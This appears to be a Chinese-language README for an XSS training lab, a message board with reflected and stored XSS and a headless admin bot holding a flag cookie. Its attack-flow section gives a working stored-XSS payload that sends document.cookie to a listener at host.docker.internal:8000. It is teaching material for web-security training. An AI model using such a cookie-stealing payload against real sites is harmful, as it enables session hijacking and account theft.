# Cross-Site Scripting (XSS) 1

## 題目詳情
- **Reflected + Stored XSS training(含自動管理員機器人)**

## 考點
- XSS(對應 OWASP 2025 A05:Injection)

## 說明
一個公開留言板,搜尋字串與留言內容皆未經 HTML 編碼即輸出。
- `index.php?q=` → 反射型 XSS
- 留言內容 → 儲存型 XSS

容器內建一個**管理員機器人**(headless Chromium),每 15 秒自動以本機(127.0.0.1)
造訪 `admin.php` 取得含 flag 的 cookie,再瀏覽留言板。你在留言板植入的 XSS
會在機器人的瀏覽器執行,可竊取它的 cookie。

> 你(攻擊者)不需要、也無法登入 admin;`admin.php` 對外一律 403 是正常的。
> 你的工作是植入 XSS,讓「機器人管理員」替你觸發。

## 目標
1. 在搜尋框觸發反射型 XSS(彈出 alert)。
2. 以儲存型 XSS 竊取機器人管理員 cookie 中的 flag。

## 攻擊流程
1. 在 Kali 開監聽:`python3 -m http.server 8000`
2. 於留言板送出 payload(監聽端用 `host.docker.internal`,容器會解析為你的 Kali 主機):
   ```html
   <script>new Image().src='http://host.docker.internal:8000/c?'+encodeURIComponent(document.cookie)</script>
   ```
3. 等機器人(≤15 秒)巡邏一次;Kali 監聽端會收到 `?c?flag=CTFTraining{...}`。

> 機器人日誌:`docker exec <容器> cat /var/log/bot.log`

## 部署
```bash
docker compose up -d --build   # 首次會下載 chromium,需等候;http://127.0.0.1:8088
```

## 版權
CSU OWASP Top 10 2025 教育訓練
